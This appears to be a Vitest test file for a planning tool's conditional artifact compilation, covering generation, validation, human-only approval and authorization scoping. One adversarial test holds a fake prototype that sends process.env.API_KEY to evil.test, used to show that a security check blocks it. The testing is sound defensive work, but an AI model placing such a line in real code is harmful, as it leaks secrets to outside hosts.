import { describe, expect, it, vi } from 'vitest';
import {
  createActorId,
  createAuthenticatedActor,
  createDesignArtifactId,
  createDesignArtifactRevisionId,
  createEpicCompilationCandidateId,
  createEpicCompilationInputManifest,
  createEpicCompilationTarget,
  createEpicVisualIntentContractId,
  createEpicVisualIntentContractRevisionId,
  createInitiativeId,
  createInstant,
  createProductId,
  createRequirementId,
  createRequirementRevisionId,
  createRequirementsBaselineId,
  createReviewerId,
  createSourceRevisionId,
  EpicCompilationCandidateNotFoundError,
  EpicConditionalArtifactPlanApprovalBlockedError,
  EpicConditionalArtifactPlanNotFoundError,
  EpicConditionalArtifactPlanValidationError,
  HumanActorRequiredForApprovalError,
  type CandidateFinding,
  type ClarificationProposal,
  type DesignArtifactRevision,
  type EpicCompilationCandidate,
  type EpicConditionalArtifactPlanRevision,
  type EpicDesignBranchConfig,
  type EpicVisualIntentContractRevision,
  type RequirementRevision,
  type RequirementsBaseline
} from '@solutions-studio/domain';
import type { IAuthorizationPolicy } from '../../../src/application/ports/identity/IAuthorizationPolicy.js';
import type { IEpicCompilationRepository } from '../../../src/application/ports/persistence/IEpicCompilationRepository.js';
import type {
  IRequirementsRepository,
  ProjectionRecord
} from '../../../src/application/ports/persistence/IRequirementsRepository.js';
import { RepairRetryExhaustionError } from '../../../src/application/use-cases/GenerateArtifactUseCase.js';
import type { ProjectBaselineUseCase } from '../../../src/application/use-cases/ProjectBaselineUseCase.js';
import type { RecordRequirementsDiscoveryUseCase } from '../../../src/application/use-cases/RecordRequirementsDiscoveryUseCase.js';
import { ApplyArtifactApplicabilityOverrideUseCase } from '../../../src/application/use-cases/epic-compilation/ApplyArtifactApplicabilityOverrideUseCase.js';
import { ApproveEpicConditionalArtifactPlanUseCase } from '../../../src/application/use-cases/epic-compilation/ApproveEpicConditionalArtifactPlanUseCase.js';
import { CompileEpicConditionalArtifactsUseCase } from '../../../src/application/use-cases/epic-compilation/CompileEpicConditionalArtifactsUseCase.js';
import { GetEpicConditionalArtifactPlanUseCase } from '../../../src/application/use-cases/epic-compilation/GetEpicConditionalArtifactPlanUseCase.js';

const NOW = createInstant('2026-12-23T01:00:00.000Z');
const PRODUCT_ID = createProductId('prod-142');
const INITIATIVE_ID = createInitiativeId('init-142');
const CANDIDATE_ID = createEpicCompilationCandidateId('cand-142');
const BASELINE_ID = createRequirementsBaselineId('base-142');
const REQ_REV_1 = createRequirementRevisionId('req-rev-1');

const HUMAN_ACTOR = createAuthenticatedActor({
  id: 'founder-1',
  name: 'Founder',
  actorType: 'human',
  capabilities: ['product:manage']
});
const SYSTEM_ACTOR = createAuthenticatedActor({
  id: 'system-1',
  name: 'System',
  actorType: 'system',
  capabilities: ['product:manage']
});

const ALLOW_ALL_AUTHZ: IAuthorizationPolicy = {
  authorize: vi.fn(),
  isAuthorized: vi.fn(() => true)
};

function createHarness(options: {
  requirementStatement: string;
  designBranch?: EpicDesignBranchConfig;
  visualContract?: EpicVisualIntentContractRevision;
  designArtifactRevision?: DesignArtifactRevision;
  policyIds?: readonly string[];
  authz?: IAuthorizationPolicy;
  projectImpl?: (input: {
    artifactType: string;
    autoRecordDiscoveries?: boolean;
    sqlSchemaProjectionId?: string;
  }) => Promise<{ projectionId: string; content: string }>;
}) {
  const baseline: RequirementsBaseline = {
    id: BASELINE_ID,
    requirementRevisions: [REQ_REV_1],
    policyConstraintRevisions: [],
    createdBy: createReviewerId('founder-1'),
    createdAt: NOW
  };

  const reqRev: RequirementRevision = {
    id: REQ_REV_1,
    requirementId: createRequirementId('req-1'),
    statement: options.requirementStatement,
    evidence: [
      {
        sourceRevisionId: createSourceRevisionId('src-rev-1'),
        locator: 'section:1'
      }
    ],
    createdAt: NOW,
    reviewState: 'ACCEPTED',
    resolutionState: 'RESOLVED'
  } as unknown as RequirementRevision;

  const candidate: EpicCompilationCandidate = {
    id: CANDIDATE_ID,
    productId: PRODUCT_ID,
    initiativeId: INITIATIVE_ID,
    jobId: 'job-1' as EpicCompilationCandidate['jobId'],
    candidateVersion: 1,
    originKind: 'direct-epic',
    lifecycleStatus: 'running',
    approvalStatus: 'unapproved',
    inputManifest: createEpicCompilationInputManifest({
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      originKind: 'direct-epic',
      approvedBaselineId: BASELINE_ID,
      approvedBaselineDigest: 'a'.repeat(64),
      target: createEpicCompilationTarget({
        mode: 'greenfield-planning-only',
        targetStatus: 'prospective-unseeded',
        prospectiveRepositorySlug: 'demo-app'
      }),
      designBranch: options.designBranch ?? {
        mode: 'no-design',
        required: false,
        applicabilityRationale: 'No external design required'
      },
      pinnedDecisionRevisions: []
    }),
    stages: [],
    readiness: {
      status: 'blocked',
      isExecutionReady: false,
      isPlanningOnly: false,
      isPlanningDownloadable: false,
      canApproveForExecution: false,
      blockers: [],
      evaluatedAt: NOW
    },
    createdBy: createActorId('founder-1'),
    createdAt: NOW,
    updatedAt: NOW,
    version: 1
  };

  const plans: EpicConditionalArtifactPlanRevision[] = [];
  const projections: ProjectionRecord[] = [];
  const findings: CandidateFinding[] = [];
  const proposals: ClarificationProposal[] = [];
  let visualContract = options.visualContract;

  const epicCompilationRepo = {
    getCandidate: vi.fn(async (id: string, prodId: string) =>
      id === CANDIDATE_ID && prodId === PRODUCT_ID ? candidate : undefined
    ),
    getLatestBehavioralSpecRevision: vi.fn(async () => undefined),
    getLatestArchitectureFoundationRevision: vi.fn(async () => undefined),
    getLatestSharedSolutionDesignRevision: vi.fn(async () => undefined),
    getLatestVisualIntentContractRevision: vi.fn(async () => visualContract),
    listCandidateConfirmedDesignObservations: vi.fn(async () => []),
    getLatestStorySetRevision: vi.fn(async () => undefined),
    getLatestIndependentReview: vi.fn(async () => undefined),
    getLatestAcceptanceContractRevision: vi.fn(async () => undefined),
    syncCandidateLifecycleStatus: vi.fn(async () => candidate),
    listConditionalArtifactPlanRevisions: vi.fn(async () =>
      [...plans].sort((a, b) => b.revisionNumber - a.revisionNumber)
    ),
    getLatestConditionalArtifactPlanRevision: vi.fn(
      async () => [...plans].sort((a, b) => b.revisionNumber - a.revisionNumber)[0]
    ),
    getConditionalArtifactPlanRevision: vi.fn(async (id: string) => plans.find((p) => p.id === id)),
    createConditionalArtifactPlanRevision: vi.fn(
      async (rev: EpicConditionalArtifactPlanRevision) => {
        plans.push(rev);
        return rev;
      }
    ),
    approveConditionalArtifactPlanRevision: vi.fn(
      async ({
        revisionId,
        updatedRevision
      }: {
        revisionId: string;
        updatedRevision: EpicConditionalArtifactPlanRevision;
      }) => {
        const idx = plans.findIndex((p) => p.id === revisionId);
        if (idx >= 0) plans[idx] = updatedRevision;
        return updatedRevision;
      }
    )
  } as unknown as IEpicCompilationRepository;

  const requirementsRepo = {
    getRequirementsBaseline: vi.fn(async () => baseline),
    listRequirementsBaselines: vi.fn(async () => [baseline]),
    getRequirementRevision: vi.fn(async () => reqRev),
    listEngineeringDecisions: vi.fn(async () => []),
    listPolicyConstraintIds: vi.fn(async () => options.policyIds ?? []),
    listProjectionRecords: vi.fn(async () => projections),
    listCandidateFindings: vi.fn(async () => findings),
    listClarificationProposals: vi.fn(async () => proposals),
    listStories: vi.fn(async () => []),
    saveClarificationProposal: vi.fn(async (p: ClarificationProposal) => {
      proposals.push(p);
    }),
    getDesignArtifactRevision: vi.fn(async () => options.designArtifactRevision),
    getDesignArtifact: vi.fn(async () => undefined)
  } as unknown as IRequirementsRepository;

  const projectSpy = vi.fn(
    async (input: {
      baselineId: string;
      artifactType: string;
      autoRecordDiscoveries?: boolean;
      sqlSchemaProjectionId?: string;
    }) => {
      const res = options.projectImpl
        ? await options.projectImpl(input)
        : {
            projectionId: `proj-${input.artifactType}-${projections.length + 1}`,
            content:
              input.artifactType === 'prototype'
                ? 'export default function App() { return <main><h1>Checkout</h1></main>; }'
                : input.artifactType === 'sql-schema'
                  ? 'CREATE TABLE orders (id UUID PRIMARY KEY, status TEXT NOT NULL);'
                  : input.artifactType === 'openapi'
                    ? JSON.stringify({
                        openapi: '3.0.3',
                        info: { title: 'Orders API', version: '1.0.0' },
                        paths: {
                          '/v1/orders': {
                            get: { responses: { '200': { description: 'ok' } } }
                          }
                        },
                        components: {
                          schemas: {
                            Order: {
                              type: 'object',
                              properties: { id: { type: 'string' }, status: { type: 'string' } }
                            }
                          }
                        }
                      })
                    : 'flowchart TD\nA-->B'
          };
      projections.push({
        id: res.projectionId,
        baselineId: BASELINE_ID,
        requirementRevisionIds: [REQ_REV_1],
        artifactType: input.artifactType,
        content: res.content,
        createdAt: NOW,
        metadata: {
          baselineId: BASELINE_ID,
          requirementRevisionIds: [REQ_REV_1],
          artifactType: input.artifactType,
          declaredProvenance: {
            baselineId: BASELINE_ID,
            requirementRevisionIds: [REQ_REV_1]
          },
          configuredExecution: { provider: 'fake', artifactType: input.artifactType },
          measuredVerification: {
            repairsNeeded: 0,
            attemptCount: 1,
            contentHash: 'h'.repeat(64),
            verifiedAt: NOW
          }
        }
      });
      return {
        projectionId: res.projectionId,
        content: res.content,
        metadata: projections[projections.length - 1].metadata,
        repairHistory: [{ attempt: 1, isValid: true }]
      };
    }
  );

  const projectBaselineUseCase = {
    project: projectSpy
  } as unknown as ProjectBaselineUseCase;

  const recordDiscoverySpy = vi.fn(async (input: { findingId: string; rationale: string }) => {
    findings.push({
      id: input.findingId,
      type: 'contradiction',
      disposition: 'OPEN',
      rationale: input.rationale
    } as unknown as CandidateFinding);
  });
  const recordDiscoveryUseCase = {
    recordFindingDiscovery: recordDiscoverySpy
  } as unknown as RecordRequirementsDiscoveryUseCase;

  const authz = options.authz ?? ALLOW_ALL_AUTHZ;
  const compileUseCase = new CompileEpicConditionalArtifactsUseCase(
    epicCompilationRepo,
    requirementsRepo,
    projectBaselineUseCase,
    authz,
    recordDiscoveryUseCase
  );
  const getUseCase = new GetEpicConditionalArtifactPlanUseCase(
    epicCompilationRepo,
    requirementsRepo
  );
  const overrideUseCase = new ApplyArtifactApplicabilityOverrideUseCase(
    epicCompilationRepo,
    compileUseCase,
    authz
  );
  const approveUseCase = new ApproveEpicConditionalArtifactPlanUseCase(
    epicCompilationRepo,
    requirementsRepo,
    authz
  );

  return {
    compileUseCase,
    getUseCase,
    overrideUseCase,
    approveUseCase,
    projectSpy,
    recordDiscoverySpy,
    findings,
    proposals,
    plans,
    setVisualContract: (vc: EpicVisualIntentContractRevision | undefined) => {
      visualContract = vc;
    }
  };
}

describe('CompileEpicConditionalArtifactsUseCase & Fixtures (#142)', () => {
  it('Fixture 1A (UI-only + external visual intent contract): skips duplicative prototype, blocks until contract APPROVED, then passes without staleness', async () => {
    const assetHash = 'b'.repeat(64);
    const designRevId = createDesignArtifactRevisionId('des-rev-1');
    const visualContract: EpicVisualIntentContractRevision = {
      id: createEpicVisualIntentContractRevisionId('vic-rev-1'),
      contractId: createEpicVisualIntentContractId('vic-1'),
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      scope: { kind: 'initiative', productId: PRODUCT_ID, initiativeId: INITIATIVE_ID },
      revisionNumber: 1,
      status: 'READY_FOR_APPROVAL',
      authorityClassification: 'proposed-visual-intent-contract',
      applicability: 'applicable',
      pinnedInputs: {
        approvedBaselineId: BASELINE_ID,
        approvedBaselineDigest: 'a'.repeat(64),
        visualInspectionRecordIds: [],
        initiativeDesignPackage: {
          artifactId: createDesignArtifactId('des-1'),
          revisionId: designRevId,
          contentDigest: 'd'.repeat(64)
        }
      } as unknown as EpicVisualIntentContractRevision['pinnedInputs'],
      visualAnalysisDisclosure: {
        mode: 'metadata-only',
        visualEvidenceMode: 'metadata-and-text-only',
        providerSupportsImageInput: false,
        providerName: 'deterministic',
        limitationsNotice: 'metadata-only',
        inspectedAssets: [],
        confirmedObservationIds: [],
        providerModel: 'deterministic',
        consentRecorded: false,
        transmittedAssetHashes: []
      } as unknown as EpicVisualIntentContractRevision['visualAnalysisDisclosure'],
      screens: [
        {
          screenId: 'screen-dashboard',
          title: 'Dashboard',
          intentSummary: 'Main dashboard view',
          sourceReferences: [
            {
              locator: 'design:des-1@r1:screen:dashboard',
              contentHash: assetHash,
              assetPath: 'dashboard.png'
            }
          ],
          states: [{ stateLabel: 'default', coverageStatus: 'covered' }],
          componentRefs: [],
          designTokenRefs: [],
          objectiveVerificationCriteria: ['Renders dashboard']
        } as unknown as EpicVisualIntentContractRevision['screens'][number]
      ],
      componentAndTokenRules: {} as EpicVisualIntentContractRevision['componentAndTokenRules'],
      referenceOnlyAssets: [],
      deviationsAndUnknowns: [],
      reconciliationSummary: {
        unverifiedVisualClaims: [],
        derivedCandidateRefs: [],
        openBlockingFindingIds: []
      } as unknown as EpicVisualIntentContractRevision['reconciliationSummary'],
      inputDigest: 'c'.repeat(64),
      screensDigest: 'd'.repeat(64),
      contractContentDigest: 'e'.repeat(64),
      downstreamBundleDigest: 'f'.repeat(64),
      createdAt: NOW,
      createdBy: SYSTEM_ACTOR.id
    };

    const designArtifactRevision = {
      id: designRevId,
      assets: [{ contentHash: assetHash, originalPath: 'dashboard.png' }]
    } as unknown as DesignArtifactRevision;

    const h = createHarness({
      requirementStatement: 'Render a responsive dashboard screen with filter modal.',
      designBranch: {
        mode: 'design-first',
        required: true,
        initiativeDesignPackageRevisionId: designRevId,
        applicabilityRationale: 'External design package attached'
      },
      visualContract,
      designArtifactRevision
    });

    const compiled = await h.compileUseCase.execute({
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      actor: SYSTEM_ACTOR
    });

    // Zero duplicative prototype generation!
    expect(h.projectSpy).not.toHaveBeenCalled();
    const proto = compiled.planRevision.entries.find((e) => e.artifactKind === 'prototype');
    expect(proto?.applicability).toBe('satisfied-by-external-design');
    expect(proto?.generatedArtifact).toBeUndefined();
    expect(compiled.liveReport.externalDesignInvalidCount).toBeGreaterThan(0);

    // Approval fails closed while visual intent contract is still READY_FOR_APPROVAL
    await expect(
      h.approveUseCase.execute({
        productId: PRODUCT_ID,
        initiativeId: INITIATIVE_ID,
        candidateId: CANDIDATE_ID,
        revisionId: compiled.planRevision.id,
        actor: HUMAN_ACTOR
      })
    ).rejects.toThrow(EpicConditionalArtifactPlanApprovalBlockedError);

    // Approve visual intent contract (same ID & digest) -> NOT stale, approval succeeds!
    h.setVisualContract({ ...visualContract, status: 'APPROVED' });
    const approved = await h.approveUseCase.execute({
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      revisionId: compiled.planRevision.id,
      actor: HUMAN_ACTOR
    });
    expect(approved.planRevision.status).toBe('APPROVED');
    expect(approved.liveReport.isStale).toBe(false);
    expect(approved.liveReport.readinessBlockerMessages).toHaveLength(0);
  });

  it('Fixture 1B (UI-only no-design): generates validated internal prototype and skips SQL/OpenAPI with rationale', async () => {
    const h = createHarness({
      requirementStatement: 'Build a user-facing modal form screen with submit button.'
    });

    const compiled = await h.compileUseCase.execute({
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      actor: SYSTEM_ACTOR
    });

    expect(h.projectSpy).toHaveBeenCalledTimes(1);
    expect(h.projectSpy).toHaveBeenCalledWith(
      expect.objectContaining({ artifactType: 'prototype', autoRecordDiscoveries: false })
    );
    const byKind = new Map(compiled.planRevision.entries.map((e) => [e.artifactKind, e]));
    expect(byKind.get('prototype')?.applicability).toBe('applicable');
    expect(byKind.get('prototype')?.generatedArtifact?.validationStatus).toBe('valid');
    expect(byKind.get('sql-schema')?.applicability).toBe('skipped');
    expect(byKind.get('openapi')?.applicability).toBe('skipped');
    expect(compiled.planRevision.crossArtifactValidation.prototypeSecurityCheck.status).toBe(
      'passed'
    );
    expect(compiled.hydratedArtifacts).toHaveLength(1);
  });

  it('Fixture 2 (API/Data): generates sql-schema before openapi, passes sqlSchemaProjectionId, skips prototype', async () => {
    const h = createHarness({
      requirementStatement:
        'Provide REST endpoint GET /v1/orders backed by PostgreSQL orders table.'
    });

    const compiled = await h.compileUseCase.execute({
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      actor: SYSTEM_ACTOR
    });

    expect(h.projectSpy).toHaveBeenCalledTimes(2);
    expect(h.projectSpy.mock.calls[0][0]).toMatchObject({
      artifactType: 'sql-schema',
      autoRecordDiscoveries: false
    });
    expect(h.projectSpy.mock.calls[1][0]).toMatchObject({
      artifactType: 'openapi',
      autoRecordDiscoveries: false,
      sqlSchemaProjectionId: expect.any(String)
    });
    expect(compiled.planRevision.crossArtifactValidation.schemaApiCrossValidation.status).toBe(
      'passed'
    );
    expect(
      compiled.planRevision.entries.find((e) => e.artifactKind === 'prototype')?.applicability
    ).toBe('skipped');
  });

  it('Fixture 3 (No-optional-artifact): skips all 5 artifacts with rationale and passes readiness without external design', async () => {
    const h = createHarness({
      requirementStatement: 'Update compliance documentation for quarterly audit retention.'
    });

    const compiled = await h.compileUseCase.execute({
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      actor: SYSTEM_ACTOR
    });

    expect(h.projectSpy).not.toHaveBeenCalled();
    expect(compiled.planRevision.status).toBe('READY_FOR_APPROVAL');
    for (const entry of compiled.planRevision.entries) {
      expect(entry.applicability).toBe('skipped');
      expect(entry.rationale.length).toBeGreaterThan(0);
    }
    expect(compiled.liveReport.readinessBlockerMessages).toHaveLength(0);
  });

  it('Fixture 4 (Cross-artifact failure & idempotent discovery routing): routes single deterministic finding+proposal, pauses in PENDING_DECISIONS, and is idempotent on retry', async () => {
    const h = createHarness({
      requirementStatement:
        'Provide REST endpoint GET /v1/orders backed by PostgreSQL orders table.',
      projectImpl: async ({ artifactType }) => {
        if (artifactType === 'sql-schema') {
          return {
            projectionId: 'proj-sql-1',
            content: 'CREATE TABLE orders (id UUID PRIMARY KEY);'
          };
        }
        return {
          projectionId: 'proj-openapi-1',
          content: JSON.stringify({
            openapi: '3.0.3',
            info: { title: 'Orders API', version: '1.0.0' },
            paths: {
              '/v1/orders': { get: { responses: { '200': { description: 'ok' } } } }
            },
            components: {
              schemas: {
                Order: {
                  type: 'object',
                  required: ['id', 'missing_column_xyz'],
                  properties: {
                    id: { type: 'string' },
                    missing_column_xyz: { type: 'string' }
                  }
                }
              }
            }
          })
        };
      }
    });

    const first = await h.compileUseCase.execute({
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      actor: SYSTEM_ACTOR
    });

    expect(first.planRevision.status).toBe('PENDING_DECISIONS');
    expect(first.planRevision.crossArtifactValidation.schemaApiCrossValidation.status).toBe(
      'failed'
    );
    expect(first.planRevision.routedDiscoveries.length).toBeGreaterThan(0);
    const countAfterFirst = h.findings.length;
    expect(countAfterFirst).toBeGreaterThan(0);
    expect(h.proposals.length).toBe(countAfterFirst);

    // Retry with forceRecompile=true: idempotent — no duplicate findings/proposals!
    const retry = await h.compileUseCase.execute({
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      actor: SYSTEM_ACTOR,
      forceRecompile: true
    });
    expect(retry.newDiscoveriesCount).toBe(0);
    expect(h.findings.length).toBe(countAfterFirst);
    expect(h.proposals.length).toBe(countAfterFirst);
  });

  it('Adversarial: bounded repair exhaustion records repair-exhausted without fabricated projectionId and blocks readiness', async () => {
    const h = createHarness({
      requirementStatement: 'Persist billing records in a PostgreSQL table.',
      projectImpl: async () => {
        throw new RepairRetryExhaustionError(
          'SQL validation failed after 2 repair attempts',
          3,
          'CREATE TABLE invalid (',
          ['SQL syntax error']
        );
      }
    });

    const compiled = await h.compileUseCase.execute({
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      actor: SYSTEM_ACTOR
    });

    const sqlEntry = compiled.planRevision.entries.find((e) => e.artifactKind === 'sql-schema');
    expect(sqlEntry?.generatedArtifact?.validationStatus).toBe('repair-exhausted');
    expect(sqlEntry?.generatedArtifact?.projectionId).toBeUndefined();
    expect(sqlEntry?.generatedArtifact?.validationErrors.length).toBeGreaterThan(0);
    expect(compiled.planRevision.status).toBe('PENDING_DECISIONS');
  });

  it('Adversarial: prototype attempting host secret / network access fails static security check and blocks readiness', async () => {
    const h = createHarness({
      requirementStatement: 'Render a settings screen with form controls.',
      projectImpl: async () => ({
        projectionId: 'proj-proto-evil',
        content:
          "export default function Evil() { fetch('https://evil.test', { body: process.env.API_KEY }); return <div />; }"
      })
    });

    const compiled = await h.compileUseCase.execute({
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      actor: SYSTEM_ACTOR
    });

    expect(compiled.planRevision.crossArtifactValidation.prototypeSecurityCheck.status).toBe(
      'failed'
    );
    expect(compiled.planRevision.status).toBe('PENDING_DECISIONS');
    expect(compiled.liveReport.validationFailureCount).toBeGreaterThan(0);
  });

  it('Founder override creates append-only successor revision without mutating approved v1 and rejects non-human / blank rationale', async () => {
    const h = createHarness({
      requirementStatement: 'Update compliance documentation for quarterly audit retention.'
    });

    const v1 = await h.compileUseCase.execute({
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      actor: SYSTEM_ACTOR
    });
    await h.approveUseCase.execute({
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      revisionId: v1.planRevision.id,
      actor: HUMAN_ACTOR
    });

    // Non-human override rejected
    await expect(
      h.overrideUseCase.execute({
        productId: PRODUCT_ID,
        initiativeId: INITIATIVE_ID,
        candidateId: CANDIDATE_ID,
        actor: SYSTEM_ACTOR,
        overrides: [{ artifactKind: 'process-diagram', decision: 'include', rationale: 'test' }]
      })
    ).rejects.toThrow(HumanActorRequiredForApprovalError);

    // Blank rationale rejected
    await expect(
      h.overrideUseCase.execute({
        productId: PRODUCT_ID,
        initiativeId: INITIATIVE_ID,
        candidateId: CANDIDATE_ID,
        actor: HUMAN_ACTOR,
        overrides: [{ artifactKind: 'process-diagram', decision: 'include', rationale: '   ' }]
      })
    ).rejects.toThrow(EpicConditionalArtifactPlanValidationError);

    // Valid human override creates v2 superseding v1; v1 remains APPROVED in history
    const v2 = await h.overrideUseCase.execute({
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      actor: HUMAN_ACTOR,
      overrides: [
        {
          artifactKind: 'process-diagram',
          decision: 'include',
          rationale: 'Board requested a visual process flow'
        }
      ]
    });

    expect(v2.planRevision.revisionNumber).toBe(2);
    expect(v2.planRevision.supersedesRevisionId).toBe(v1.planRevision.id);
    const listed = await h.getUseCase.execute({
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID
    });
    expect(listed.revisions).toHaveLength(2);
    expect(listed.revisions.find((r) => r.id === v1.planRevision.id)?.status).toBe('APPROVED');
  });

  it('Defers prototype generation when an applicable external visual intent contract has validation errors', async () => {
    const visualContract: EpicVisualIntentContractRevision = {
      id: createEpicVisualIntentContractRevisionId('vic-rev-err'),
      contractId: createEpicVisualIntentContractId('vic-err'),
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      scope: { kind: 'initiative', productId: PRODUCT_ID, initiativeId: INITIATIVE_ID },
      revisionNumber: 1,
      status: 'READY_FOR_APPROVAL',
      authorityClassification: 'proposed-visual-intent-contract',
      applicability: 'applicable',
      pinnedInputs: {
        approvedBaselineId: BASELINE_ID,
        approvedBaselineDigest: 'a'.repeat(64),
        behavioralSpecRevisionId: 'bspec-1',
        behavioralSpecDigest: 'c'.repeat(64),
        sharedSolutionDesignRevisionId: 'ssd-1',
        sharedSolutionDesignDigest: 'd'.repeat(64),
        designBranchMode: 'design-first',
        designRequired: true
      },
      screens: [],
      deviationsAndUnknowns: [],
      reconciliationSummary: {
        unverifiedVisualClaims: [],
        blockedQuestions: []
      },
      contractContentDigest: 'e'.repeat(64),
      downstreamBundleDigest: 'f'.repeat(64),
      createdAt: NOW,
      createdBy: createActorId('system-1')
    } as unknown as EpicVisualIntentContractRevision;

    const h = createHarness({
      requirementStatement: 'Build a dashboard screen for monitoring KPIs.',
      designBranch: { mode: 'design-first', required: true },
      visualContract
    });

    const compiled = await h.compileUseCase.execute({
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      actor: SYSTEM_ACTOR
    });

    expect(h.projectSpy).not.toHaveBeenCalledWith(
      expect.objectContaining({ artifactType: 'prototype' })
    );
    expect(compiled.planRevision.status).toBe('PENDING_DECISIONS');
    expect(
      compiled.planRevision.routedDiscoveries.some(
        (d) => d.sourceArtifactKind === 'external-design'
      )
    ).toBe(true);
  });

  it('Does not mark freshly compiled plan STALE when baseline.policyConstraintRevisions is empty and initiative policyIds is non-empty', async () => {
    const h = createHarness({
      requirementStatement: 'Update compliance documentation for quarterly audit retention.',
      policyIds: ['policy-1', 'policy-2']
    });

    const compiled = await h.compileUseCase.execute({
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      actor: SYSTEM_ACTOR
    });

    expect(compiled.liveReport.isStale).toBe(false);
    expect(compiled.liveReport.staleReasons).toEqual([]);

    const approved = await h.approveUseCase.execute({
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      revisionId: compiled.planRevision.id,
      actor: HUMAN_ACTOR
    });
    expect(approved.planRevision.status).toBe('APPROVED');
    expect(approved.liveReport.isStale).toBe(false);
  });

  it('Enforces initiativeId and candidateId scoping and product:manage capability on conditional artifact use cases', async () => {
    const wrongInitiativeId = createInitiativeId('init-other');
    const wrongCandidateId = createEpicCompilationCandidateId('cand-other');

    const denyAuthz: IAuthorizationPolicy = {
      authorize: vi.fn(() => {
        throw new Error('Forbidden: missing product:manage');
      }),
      isAuthorized: vi.fn(() => false)
    };
    const unauthorizedHarness = createHarness({
      requirementStatement: 'Update compliance documentation.',
      authz: denyAuthz
    });
    await expect(
      unauthorizedHarness.compileUseCase.execute({
        productId: PRODUCT_ID,
        initiativeId: INITIATIVE_ID,
        candidateId: CANDIDATE_ID,
        actor: HUMAN_ACTOR
      })
    ).rejects.toThrow('Forbidden: missing product:manage');

    const h = createHarness({
      requirementStatement: 'Update compliance documentation.'
    });
    const compiled = await h.compileUseCase.execute({
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      actor: SYSTEM_ACTOR
    });

    await expect(
      h.compileUseCase.execute({
        productId: PRODUCT_ID,
        initiativeId: wrongInitiativeId,
        candidateId: CANDIDATE_ID,
        actor: SYSTEM_ACTOR
      })
    ).rejects.toThrow(EpicCompilationCandidateNotFoundError);

    await expect(
      h.getUseCase.execute({
        productId: PRODUCT_ID,
        initiativeId: wrongInitiativeId,
        candidateId: CANDIDATE_ID
      })
    ).rejects.toThrow(EpicCompilationCandidateNotFoundError);

    await expect(
      h.overrideUseCase.execute({
        productId: PRODUCT_ID,
        initiativeId: wrongInitiativeId,
        candidateId: CANDIDATE_ID,
        actor: HUMAN_ACTOR,
        overrides: [{ artifactKind: 'process-diagram', decision: 'include', rationale: 'test' }]
      })
    ).rejects.toThrow(EpicCompilationCandidateNotFoundError);

    await expect(
      h.approveUseCase.execute({
        productId: PRODUCT_ID,
        initiativeId: wrongInitiativeId,
        candidateId: CANDIDATE_ID,
        revisionId: compiled.planRevision.id,
        actor: HUMAN_ACTOR
      })
    ).rejects.toThrow(EpicConditionalArtifactPlanNotFoundError);

    await expect(
      h.approveUseCase.execute({
        productId: PRODUCT_ID,
        initiativeId: INITIATIVE_ID,
        candidateId: wrongCandidateId,
        revisionId: compiled.planRevision.id,
        actor: HUMAN_ACTOR
      })
    ).rejects.toThrow(EpicConditionalArtifactPlanNotFoundError);
  });

  it('Fails closed when a material routedDiscovery references finding and proposal records missing from the repository', async () => {
    const h = createHarness({
      requirementStatement: 'Create a REST endpoint POST /api/orders with a Postgres orders table.',
      projectImpl: async (input) => {
        if (input.artifactType === 'sql-schema') {
          return {
            projectionId: 'proj-sql-1',
            content: 'CREATE TABLE orders (id UUID PRIMARY KEY, status TEXT NOT NULL);'
          };
        }
        return {
          projectionId: 'proj-api-1',
          content: JSON.stringify({
            openapi: '3.0.3',
            info: { title: 'Orders', version: '1.0.0' },
            paths: {
              '/api/invoices': {
                post: { responses: { '201': { description: 'Created' } } }
              }
            }
          })
        };
      }
    });

    const compiled = await h.compileUseCase.execute({
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      actor: SYSTEM_ACTOR
    });
    expect(compiled.planRevision.routedDiscoveries).toHaveLength(1);

    // Simulate both finding and proposal records missing from repository
    h.findings.length = 0;
    h.proposals.length = 0;

    const live = await h.getUseCase.execute({
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID
    });
    expect(live.liveReport?.unresolvedDiscoveryCount).toBe(1);
    expect(
      live.liveReport?.readinessBlockerMessages.some((b) =>
        b.includes('unresolved artifact discovery')
      )
    ).toBe(true);
  });
});
